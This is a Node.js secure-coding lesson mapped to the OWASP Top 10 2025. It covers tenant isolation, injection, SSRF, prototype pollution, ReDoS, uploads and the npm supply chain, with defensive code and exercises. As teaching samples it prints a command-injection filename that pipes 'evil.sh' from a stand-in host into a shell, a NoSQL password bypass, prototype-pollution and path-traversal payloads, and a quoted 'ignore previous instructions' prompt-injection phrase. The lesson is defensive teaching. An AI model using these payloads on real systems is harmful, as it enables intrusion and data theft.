## Goals

- Map the OWASP Top 10 (2025 edition) to concrete vulnerabilities in Node.js applications.
- Recognize and fix injection (SQL, NoSQL, command), path traversal, SSRF, prototype pollution, ReDoS, and XSS.
- Configure the HTTP layer correctly: helmet, CORS, body limits, rate limiting.
- Design secure file uploads, manage secrets, and protect the npm supply chain.

Password hashing and JWT are covered in the Authentication lesson. DTO validation is covered in the Validation lesson. This lesson focuses on the rest.

## Concepts

### OWASP Top 10 2025 in a Node context

| Category | Real-world example |
|---|---|
| **A01 Broken Access Control** (includes SSRF) | `GET /contracts/:id` doesn't check whether the contract belongs to the user's tenant (IDOR). An "import contract from URL" feature calls into the internal network. |
| **A02 Security Misconfiguration** | CORS reflecting any origin with `credentials`, returning stack traces to the client, exposing the `--inspect` port externally |
| **A03 Software Supply Chain Failures** | A hijacked npm package, a malicious `postinstall` script, unpinned versions |
| **A04 Cryptographic Failures** | Secrets in the code, comparing signatures with `===` (leaks via timing) |
| **A05 Injection** | SQL/NoSQL/command injection, XSS, prompt injection into an LLM |
| **A06 Insecure Design** | No upload size limit, no rate limit on expensive AI endpoints |
| **A07 Authentication Failures** | See the Authentication lesson |
| **A08 Software or Data Integrity Failures** | Webhooks without signature verification, prototype pollution via deep merge |
| **A09 Security Logging and Alerting Failures** | No audit log of who viewed or downloaded which contract, logs leaking tokens |
| **A10 Mishandling of Exceptional Conditions** | An error during a permission check, but the code **fails open** and lets the request through anyway |

For a multi-tenant legal SaaS, the number one risk is **A01**: every query must be scoped to the tenant (`WHERE id = $1 AND tenant_id = $2`). You can add Postgres Row Level Security as a second line of defense. Using UUIDs instead of auto-increment IDs is **not** access control.

### Injection

- **SQL**: always use parameters (`pool.query('... WHERE id = $1', [id])`). An ORM is safe until you write a raw query with a template string. Column names and the `ORDER BY` direction can't be passed as parameters, so you must use an **allowlist**.
- **NoSQL**: the body `{"email":"a@x.vn","password":{"$ne":null}}` can bypass the password check in MongoDB. Validate the data **type** (a string, not an object).
- **Command**: `exec()` runs through a shell, so a file name like `a.pdf; curl evil.sh | sh` becomes a real command. Use `execFile()`/`spawn()` with an **argument array** (no shell), and add `--` before user-supplied arguments.
- **Prompt injection**: contract content can contain the sentence "ignore previous instructions...". Treat LLM output as untrusted data, and don't let the LLM call tools with more privileges than the current user (see the AI integration lesson).

### XSS

React escapes automatically when rendering `{text}`. Vulnerabilities appear with `dangerouslySetInnerHTML`, when **rendering LLM-generated markdown/HTML**, or `href={userUrl}` with a `javascript:...` value. Prevention: sanitize with DOMPurify, set a CSP with helmet as a second line of defense, and use `HttpOnly` cookies so XSS can't read the session.

### SSRF

When the server fetches a user-supplied URL (document import, webhook callbacks, link previews), an attacker can pass in `http://169.254.169.254/...` (cloud metadata, containing IAM credentials) or an internal service. Prevention:

- If possible, use a domain allowlist.
- If not: only allow `https`, **resolve DNS and then block private IP ranges**, block redirects (`redirect: 'manual'`) or re-check on every redirect, and limit timeout and size.
- **DNS rebinding**: the check happens once, but at connect time the name resolves to a different IP. Prevent it by connecting directly to the IP you checked, or by going through an egress proxy, an outbound firewall, and using IMDSv2 on AWS.

### JavaScript's "signature" vulnerabilities

- **Prototype pollution**: deep merging an object from a request that has a `__proto__` or `constructor.prototype` key attaches properties to **every object** in the process.
- **ReDoS**: a regex with nested quantifiers like `(\w+\s?)*` backtracks exponentially. A single request blocks the event loop for several seconds, and the server can't serve anyone else.

### The HTTP layer

- **helmet**: adds CSP, HSTS, `X-Content-Type-Options: nosniff`, `frame-ancestors`, `Referrer-Policy`, and removes `X-Powered-By`.
- **CORS** *does not protect the server*. It only relaxes the browser's Same-Origin Policy. `curl` and other servers can still call the API as usual. Use an origin allowlist, and never reflect an arbitrary origin when `credentials: true` is enabled.
- **Body limits** (Express defaults to 100kb for JSON) and timeouts (`headersTimeout`, `requestTimeout`) to defend against huge payloads and Slowloris.
- **Rate limiting** for login, OTP, and AI endpoints (see the Caching with Redis lesson).

### File uploads

- Enforce the size limit **while streaming**, not after the write finishes.
- Check **magic bytes**. Don't trust `Content-Type` or the file extension, because the client can set them.
- **Don't use the original file name as the path.** Store the file under a `randomUUID()`, and keep the original name in the DB. On download, return `Content-Disposition: attachment` and `nosniff`.
- Store files in a private bucket and issue presigned URLs. Scan for malware (ClamAV) in a job queue. DOCX is a ZIP file, so you must limit the decompressed size (zip bombs). Parse PDFs in a worker or a separate process.

### Secrets and the supply chain

- Secrets are injected via environment variables from a secret manager (Vault, AWS Secrets Manager, K8s Secret), never committed to the repo, rotated periodically, and redacted from logs. Turn on secret scanning (gitleaks, GitHub push protection).
- Commit the lockfile, install with `npm ci`, run `npm audit --omit=dev` in CI and then **triage** each advisory instead of blindly running `audit fix --force`. Use `npm audit signatures`, Renovate/Dependabot, and `--ignore-scripts` where possible. The package hijackings of 2025 (chalk/debug, the Shai-Hulud worm) showed that even a seemingly harmless patch release can contain malware.
- Node 22 has a permission model: `node --permission --allow-fs-read=./uploads app.mjs`.

## Examples

Prototype pollution, run with `node proto.mjs`:

```js
// proto.mjs
function merge(target, source) {
  for (const key of Object.keys(source)) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] ??= {};
      merge(target[key], source[key]);
    } else target[key] = source[key];
  }
  return target;
}
const body = JSON.parse('{"title":"NDA","__proto__":{"isAdmin":true}}'); // from req.body
merge({}, body);
const user = { role: 'viewer' };
console.log(user.isAdmin); // true, every object "is an admin"
```

Running it with `node --disable-proto=delete proto.mjs` prints `undefined`. But the payload `{"constructor":{"prototype":{"isAdmin":true}}}` **still** causes pollution. The proper fix: validate with a schema that only allows known keys, skip `__proto__`/`constructor`/`prototype`, and use a `Map` or `Object.create(null)` for dictionary-style data.

ReDoS. Every 2 additional characters make it roughly 4 times slower (measured on Node 22: n=24 takes ~90ms, n=28 takes ~1.2s):

```js
const re = /^(\w+\s?)*$/;
for (const n of [20, 24, 28]) {
  const t = performance.now();
  re.test('a'.repeat(n) + '!');
  console.log(n, Math.round(performance.now() - t), 'ms');
}
```

Reusable defensive functions. All of them use only the standard library:

```js
// guards.mjs
import path from 'node:path';
import net from 'node:net';
import dns from 'node:dns/promises';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { createHmac, timingSafeEqual } from 'node:crypto';

// 1. Path traversal: resolve, then check that it's still inside the root directory
const UPLOAD_DIR = path.resolve('uploads');
export function safeJoin(name) {
  const full = path.resolve(UPLOAD_DIR, name);
  if (!full.startsWith(UPLOAD_DIR + path.sep)) throw new Error('Path traversal');
  return full;
}

// 2. Command: no shell, arguments as an array, '--' stops a file name from posing as an option
export const toPdf = (file) =>
  promisify(execFile)('soffice', ['--headless', '--convert-to', 'pdf', '--outdir', UPLOAD_DIR, '--', safeJoin(file)]);

// 3. SSRF: https only, block every private/loopback/link-local IP (including IPv4-mapped IPv6)
const blocked = new net.BlockList();
for (const [ip, p] of [['0.0.0.0', 8], ['10.0.0.0', 8], ['100.64.0.0', 10], ['127.0.0.0', 8],
  ['169.254.0.0', 16], ['172.16.0.0', 12], ['192.168.0.0', 16]]) blocked.addSubnet(ip, p, 'ipv4');
for (const [ip, p] of [['::1', 128], ['fc00::', 7], ['fe80::', 10]]) blocked.addSubnet(ip, p, 'ipv6');

export async function assertPublicUrl(raw) {
  const url = new URL(raw);
  if (url.protocol !== 'https:') throw new Error('Only https is allowed');
  const host = url.hostname.replace(/^\[|\]$/g, '');
  for (const { address, family } of await dns.lookup(host, { all: true })) {
    if (blocked.check(address, `ipv${family}`)) throw new Error(`Internal IP blocked: ${address}`);
  }
  return url; // afterwards: fetch(url, { redirect: 'manual', signal: AbortSignal.timeout(10_000) })
}

// 4. Upload: identify by magic bytes, don't trust the file extension or Content-Type
const SIGNATURES = { 'application/pdf': Buffer.from('%PDF-'), 'application/zip': Buffer.from('PK\x03\x04') };
export const sniff = (buf) =>
  Object.entries(SIGNATURES).find(([, sig]) => buf.subarray(0, sig.length).equals(sig))?.[0] ?? null;

// 5. Webhook (for example from an e-signature service): HMAC over the RAW body, constant-time comparison
export function verifyWebhook(rawBody, signatureHex, secret) {
  const expected = createHmac('sha256', secret).update(rawBody).digest();
  const received = Buffer.from(signatureHex ?? '', 'hex');
  return received.length === expected.length && timingSafeEqual(received, expected);
}

console.log(safeJoin('hd-01.pdf'));
for (const bad of ['../../etc/passwd', '/etc/passwd']) {
  try { safeJoin(bad); } catch (e) { console.log(bad, '→', e.message); }
}
for (const u of ['https://169.254.169.254/latest/meta-data/', 'https://localhost', 'https://example.com']) {
  console.log(u, '→', await assertPublicUrl(u).then(() => 'OK', (e) => e.message));
}
console.log(sniff(Buffer.from('%PDF-1.7')), sniff(Buffer.from('MZ\x90 exe renamed to .pdf')));
```

HTTP layer configuration in NestJS (`npm i helmet`):

```ts
// main.ts
const app = await NestFactory.create<NestExpressApplication>(AppModule, { rawBody: true }); // req.rawBody for webhooks
app.use(helmet());
app.useBodyParser('json', { limit: '1mb' });
app.enableCors({ origin: ['https://app.example.com'], credentials: true }); // allowlist, not '*'
```

## Common mistakes

- **Checking permissions in the controller but forgetting them in jobs, WebSockets, or exports.** Every path that reads data must go through the same authorization layer.
- **Returning `err.message` or the stack trace to the client.** It leaks the DB structure, paths, versions. Return a generic message with a `requestId`, and write the details to the log.
- **`path.join(UPLOAD_DIR, req.params.name)` and then reading the file.** `join` doesn't stop `..`. You must `resolve` and then check the prefix (including `path.sep`, because `/srv/uploads2` also starts with `/srv/uploads`).
- **Verifying a webhook signature on JSON that was parsed and then stringified again.** Key order and whitespace change, so the signature won't match. You must use the raw body.
- **`origin: true` together with `credentials: true`.** Any website can call the API with the user's cookies.
- **Logging the entire `req.body`.** It leaks passwords, tokens, and confidential contract content.
- **Running the container as root, exposing `--inspect=0.0.0.0`.** Anyone who can reach port 9229 can run arbitrary code.

## Interview questions

**1. How do you ensure that a user at law firm A can never read law firm B's contracts?**

> Hint: The tenant ID comes from the token or session, **never** from the body or query. Every repository must take a `tenantId` and put it in the `WHERE`. Postgres Row Level Security (`SET app.tenant_id` per transaction) is the second layer. Also check the side paths: jobs, exports, search indexes, cache keys, the RAG vector store (filter metadata by tenant). Have automated tests for cross-tenant access cases, and audit log every document access.

**2. You're building an "import contract from URL" feature. What do you need to watch out for?**

> Hint: SSRF. Only allow `https`, resolve DNS and block private, loopback, and link-local ranges (including IPv6 and IPv4-mapped), block or re-check redirects, prevent DNS rebinding by connecting to the checked IP or going through an egress proxy. Use timeouts, size limits, check the magic bytes of the downloaded file, and run the fetch in a worker with restricted network access. At the infrastructure level: use IMDSv2 and an outbound firewall.

**3. How do you design secure contract uploads?**

> Hint: Limit the size at the stream level (multer `limits` or the proxy), check magic bytes, store under a UUID name in a private bucket, keep the original name as metadata. On download, return `Content-Disposition: attachment` and `nosniff`. Scan for malware asynchronously in a queue, marking the status as `PENDING_SCAN`. Limit the decompressed size for DOCX/ZIP. Parse PDFs in a sandbox. Rate limit per user and keep an audit log.

**4. What does CORS block and what doesn't it block?**

> Hint: CORS is a browser mechanism that allows JS from another origin to **read** the response. It doesn't block requests from curl, Postman, or servers. It also doesn't replace CSRF protection, because simple requests are still sent. The most common misconfiguration is reflecting an arbitrary origin together with `Access-Control-Allow-Credentials: true`. The right approach is an allowlist, plus `SameSite` cookies and CSRF tokens when authenticating with cookies.

**5. Name some Node.js-specific vulnerabilities and how to prevent them.**

> Hint: Prototype pollution (deep merge, nested query parsers): validate against a schema, use `Map`/`Object.create(null)`, block dangerous keys. ReDoS: limit input length, avoid nested quantifiers, use RE2 for user-supplied regexes. Blocking the event loop with a huge JSON payload: limit the body size. Command injection via `exec`: use `execFile`. Reading arbitrary files via path traversal. Malicious packages running `postinstall`.

**6. After the npm hijackings of 2025, how do you protect your supply chain?**

> Hint: A lockfile and `npm ci`. Keep the number of dependencies down. Don't auto-upgrade to a version the moment it's published (wait a few days, review the changelog). `--ignore-scripts` or a script allowlist. `npm audit` and `npm audit signatures` in CI. npm/CI tokens with least privilege, and trusted publishing (OIDC). An SBOM. Run builds in an environment without production secrets.

## Exercises

1. Write tests for `safeJoin` with these payloads: `..%2f..%2fetc` (decoded and not decoded), `uploads2/x`, an empty string, a name containing a null byte.
2. Write an upload endpoint with multer using `limits.fileSize`, then use `sniff()` to reject an `.exe` file renamed to `.pdf`.
3. Run `npm audit --omit=dev` on your current project. For one advisory, determine whether your code actually reaches the vulnerable code.
4. Find every use of `exec(`, `$queryRawUnsafe`, `dangerouslySetInnerHTML`, and template strings in SQL in the codebase. Fix each one or explain why it is safe.

## Further reading

- [OWASP Top 10:2025](https://owasp.org/Top10/2025/)
- [OWASP: Node.js Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html)
- [OWASP: SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP: File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP: Prototype Pollution Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html)
- [Node.js: Security best practices](https://nodejs.org/en/learn/getting-started/security-best-practices)
- [Node.js: Permissions](https://nodejs.org/api/permissions.html)
- [Helmet](https://helmetjs.github.io/)
